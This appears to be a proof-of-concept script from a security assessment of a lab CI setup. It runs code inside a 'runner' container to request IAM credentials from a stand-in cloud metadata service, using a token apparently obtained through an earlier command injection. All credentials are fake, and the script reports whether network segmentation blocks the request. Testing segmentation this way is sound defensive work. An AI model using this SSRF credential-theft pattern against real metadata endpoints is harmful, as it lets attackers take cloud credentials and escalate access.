"""PoC A10: Server-side request forgery - runner-side SSRF to metadata.

A plugin running inside the runner can reach the internal cloud-metadata
stand-in (metadata.internal) because the production segment is flat. The PoC
simulates the plugin by executing code in the runner's network namespace and
pulling the crown-jewel credential.
"""

from __future__ import annotations

import subprocess

SCRIPT = r"""
import json, urllib.request

TOKEN = "metadata-fake-token-0001"  # discovered via the A03 command injection
url = "http://metadata.internal:8080/latest/meta-data/iam/security-credentials/deploy-runner-role"
req = urllib.request.Request(url, headers={"X-Metadata-Token": TOKEN})
with urllib.request.urlopen(req, timeout=5) as resp:
    creds = json.load(resp)
print("AccessKeyId:", creds["AccessKeyId"])
assert creds["AccessKeyId"].startswith("AKIA-FAKE"), "metadata not reachable"
print("PoC A10: SSRF from runner to metadata service succeeded")
"""


def main() -> None:
    out = subprocess.run(
        ["docker", "compose", "exec", "-T", "runner", "python3", "-c", SCRIPT],
        capture_output=True, text=True, check=False,
    )
    print(out.stdout)
    if out.returncode != 0:
        reason = (out.stderr.strip().splitlines() or ["unknown error"])[-1]
        print(f"PoC A10: metadata service not reachable from runner (blocked): {reason}")
        raise SystemExit(1)
    print("PoC A10: flat network + SSRF from runner to metadata: SUCCESS")


if __name__ == "__main__":
    main()
